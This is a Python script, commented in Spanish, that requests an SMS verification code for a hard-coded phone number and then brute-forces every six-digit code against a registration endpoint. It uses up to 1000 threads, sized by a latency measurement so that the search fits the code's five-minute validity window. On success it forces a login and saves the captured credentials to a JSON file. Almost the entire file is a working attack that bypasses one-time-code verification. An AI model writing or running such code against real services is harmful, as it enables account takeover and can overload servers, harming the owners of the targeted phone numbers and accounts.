import uuid
import time
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed
from localhostprueba import AuthClient

auth = AuthClient()
ct = str(uuid.uuid4())          # mismo token en reserve y register

phone = "53073496"

print("Solicitando SMS...", flush=True)
auth.reserve(phone, client_token=ct)
print("SMS solicitado. Iniciando brute force 000000 → 999999...", flush=True)

LOTE   = 5000                   # códigos por tanda (lo que pediste)
HILOS  = 300                    # hilos reales concurrentes (se ajusta abajo)
TOTAL  = 1_000_000              # 000000 .. 999999

# ─────────────────────────────────────────────────────────────
# MEDICIÓN DE LATENCIA (antes del brute force)
# ─────────────────────────────────────────────────────────────
print("\n📊 Midiendo latencia de register...", flush=True)
_N = 20
_t0 = time.time()
_ok = 0
for i in range(_N):
    try:
        auth.register(phone, f"{i:06d}", client_token=ct)
        _ok += 1
    except Exception:
        pass
_dt = time.time() - _t0
_lat = _dt / max(_ok, 1)

_req_s_necesarios = TOTAL / 300.0          # 5 min = 300 s
_hilos_recomendados = int(_req_s_necesarios * _lat * 1.2)
_hilos_recomendados = max(10, min(_hilos_recomendados, 1000))

print(f"   latencia media : {_lat*1000:.1f} ms  ({_ok}/{_N} ok)", flush=True)
print(f"   req/s necesarios para 5 min : {_req_s_necesarios:.0f}", flush=True)
print(f"   hilos recomendados : {_hilos_recomendados}", flush=True)
if _lat > 0.3:
    print("   ⚠️  latencia >300 ms → 5 min IMPOSIBLE con AuthClient síncrono", flush=True)
elif _hilos_recomendados > 600:
    print("   ⚠️  muchos hilos → riesgo de saturar el server o GIL", flush=True)

HILOS = _hilos_recomendados
print(f"   usando HILOS = {HILOS}\n", flush=True)
# ─────────────────────────────────────────────────────────────

stop_event = threading.Event()
lock = threading.Lock()
resultado = None


def intentar(code):
    """Prueba un código. Devuelve (code, creds) si acierta, None si falla."""
    if stop_event.is_set():
        return None
    try:
        creds = auth.register(phone, code, client_token=ct)
        if creds and creds.passwd:
            with lock:
                if not stop_event.is_set():
                    stop_event.set()
                    return code, creds
        return None
    except Exception:
        return None


_t_inicio = time.time()

with ThreadPoolExecutor(max_workers=HILOS) as pool:
    for inicio in range(0, TOTAL, LOTE):
        if stop_event.is_set():
            break
        fin = min(inicio + LOTE, TOTAL)
        codes = [f"{i:06d}" for i in range(inicio, fin)]
        print(f"🔍 {codes[0]} ... {codes[-1]}", flush=True)

        futuros = [pool.submit(intentar, c) for c in codes]
        for f in as_completed(futuros):
            res = f.result()
            if res:
                resultado = res
                stop_event.set()
                for ff in futuros:
                    ff.cancel()
                break

_t_total = time.time() - _t_inicio
print(f"⏱  brute force: {_t_total:.1f} s", flush=True)

if resultado:
    code, creds = resultado
    print(f"✅ Código SMS: {code}", flush=True)
    auth.login(creds, force=True)
    creds.save("credenciales.json")
    print("Listo. Guardado en credenciales.json")
    print("Usuario:", creds.username)
else:
    print("❌ No se encontró código válido en 000000-999999")
